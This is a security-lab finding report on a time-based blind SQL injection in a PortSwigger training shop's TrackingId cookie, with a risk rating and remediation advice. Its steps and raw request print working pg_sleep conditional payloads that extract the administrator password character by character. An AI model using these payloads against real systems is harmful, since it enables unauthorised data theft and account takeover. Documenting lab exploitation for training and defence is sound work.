# SQLI-015: Blind SQL injection with time delays and information retrieval

**Author:** Badal Singh
**Date:** 24/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** Blind SQL injection with time delays and information retrieval

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-015 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, automatable via Burp Intruder, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /` on the shop application (`TrackingId` cookie) |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `TrackingId` cookie is concatenated directly into a SQL query without parameterization. This finding extends the unconditional time-delay injection documented in SQLI-014 into a full conditional, time-based blind extraction, following the same character-by-character approach used against the UI-based oracle in SQLI-011 and the error-based oracle in SQLI-012, but using elapsed response time as the true/false signal instead. This technique applies even where neither a distinguishable page element nor a distinguishable error is available.

The underlying query is most likely of this form:

```sql
SELECT TrackingId FROM tracking WHERE TrackingId = '<cookie>'
```

## Steps to reproduce

1. Confirm the existence of a `users` table using a conditional delay: `TrackingId=xyz' || (SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users LIMIT 1)--`. The response takes approximately 10 seconds, confirming the table exists. See Figure 1.
2. Confirm the existence of an `administrator` user the same way, scoping the subquery with `WHERE username='administrator'`: `TrackingId=xyz' || (SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--`. The response again takes approximately 10 seconds. See Figure 2.
3. Determine the password length by conditioning the delay on `LENGTH(password)>N`:
   `TrackingId=xyz' || (SELECT CASE WHEN (username='administrator' AND LENGTH(password)>3) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--`
   Incrementing `N` until the delay stops confirmed a password length of 20 characters.
4. Extract the password one character at a time using Burp Intruder, with a cluster bomb/character-position attack against the payload:
   `TrackingId=xyz' || (SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--`
   with the character position (password,`1`,1) and the test character (`'a'`) as Intruder payload positions, and response time (a ~10-second delay) used as the signal for a true match at each position.
5. Repeating across all 20 character positions recovered the full administrator password: `ehhn1zfodwvq2dcfhm44`.
6. Logged in as `administrator` using the recovered password, confirming full account takeover. The lab was marked solved.

## Impact

An unauthenticated attacker can use a purely time-based oracle to extract arbitrary data from the database one character at a time, with no reliance on page content or error messages at all — only elapsed response time. Demonstrated here, this recovered the `administrator` account's password in full, and the recovered credentials were then used to log in as that account, confirming full account takeover of the highest-privilege user. The risk is rated High, consistent with the equivalent extraction findings in SQLI-011, SQLI-012, and SQLI-013, since the eventual impact (full credential disclosure leading to account takeover) is the same; only the oracle differs.

The same secondary issue observed in prior findings applies here: passwords are stored in cleartext rather than hashed, compounding the severity of this finding independently of the injection vulnerability itself.

Time-based extraction of this kind is the slowest of the techniques demonstrated against this application (each of the 20 characters required up to 10 seconds per candidate tested), but it is also the hardest for an application to defend against through output changes alone, since it depends on neither visible content nor error behavior, only elapsed time.

## Evidence

![Figure 1: Request with a conditional pg_sleep delay confirming the existence of the users table, response delayed by approximately 10 seconds (session cookie redacted)](evidence/sqli-lab15-table.png)

*Figure 1: Request with `TrackingId=...' || (SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users LIMIT 1)--`, confirming the existence of the `users` table via an observed ~10-second delay. Session cookie redacted.*

![Figure 2: Request with a conditional pg_sleep delay scoped to the administrator username, response delayed by approximately 10 seconds (session cookie redacted)](evidence/sqli-lab15-username.png)

*Figure 2: Request with `TrackingId=...' || (SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--`, confirming the existence of the `administrator` user via an observed ~10-second delay. Session cookie redacted.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot alter the query's logical structure or invoke database functions such as `pg_sleep()`.
- **Defense in depth:**
  - Apply least-privilege database accounts, and where supported, restrict or revoke execute privileges on functions that are not required by the application (such as `pg_sleep` and other delay- or system-level functions).
  - Monitor and alert on abnormally slow responses from a single client or session, which can indicate active time-based blind SQLi extraction in progress.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext.
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Lifestyle HTTP/2
Host: 0a84000a03a18d2b800fcc02009800d9.web-security-academy.net
Cookie: TrackingId=AN40FbUs6JEHj4e7' || (SELECT CASE WHEN (SUBSTRING(password,20,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--; session=[REDACTED]
Referer: https://0a84000a03a18d2b800fcc02009800d9.web-security-academy.net/
```
